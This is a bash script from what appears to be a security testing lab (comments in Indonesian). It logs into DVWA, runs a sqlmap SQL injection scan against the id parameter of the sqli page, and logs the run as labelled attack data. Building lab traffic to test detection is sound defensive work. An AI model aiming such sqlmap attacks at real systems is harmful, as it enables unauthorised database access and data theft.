#!/usr/bin/env bash
# sqli.sh — Skenario S2: SQL injection pada DVWA.
# attack_type: web_sqli | expected_severity: high | alat: sqlmap
# Jalankan di kontainer attacker:
#   docker compose -f lab/docker-compose.yml exec \
#     -e LAB_ACK=I_AM_IN_THE_LAB attacker /lab/scripts/sqli.sh

set -euo pipefail
# shellcheck source=/dev/null
source "$(dirname "$0")/_common.sh"
# shellcheck source=/dev/null
source "$(dirname "$0")/_dvwa.sh"

dvwa_login

echo "[S2] SQL injection (sqlmap) ke http://$TARGET/vulnerabilities/sqli/"
timeout 180 sqlmap \
  -u "http://$TARGET/vulnerabilities/sqli/?id=1&Submit=Submit" \
  --cookie="$DVWA_COOKIE" \
  --batch --flush-session --level 1 --risk 1 \
  --timeout 10 --retries 1 --technique=BEU \
  >/dev/null 2>&1 || true

log_run "sqli-$(date +%s)" "web_sqli" "high" "sqlmap" \
  "SQL injection sqlmap pada parameter id DVWA"
